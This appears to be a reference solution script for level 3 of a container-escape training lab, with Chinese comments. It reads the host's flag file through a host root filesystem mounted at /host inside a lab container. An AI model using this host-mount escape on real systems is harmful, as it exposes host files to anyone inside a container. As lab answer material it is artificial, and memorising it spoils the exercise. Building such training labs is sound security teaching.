#!/usr/bin/env bash
# 第 3 关参考解法：宿主机根目录就挂在 /host，直接读 flag。
here="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source-path=SCRIPTDIR
# shellcheck source=../../scripts/lib.sh
. "$here/../../scripts/lib.sh"
lab::init_docker
FP="$(lab::flag_path 03)"
captured="$($DOCKER exec escape-lab-03 sh -c "cat /host$FP")"
echo "抓到：$captured"
lab::check_flag 03 "$captured"
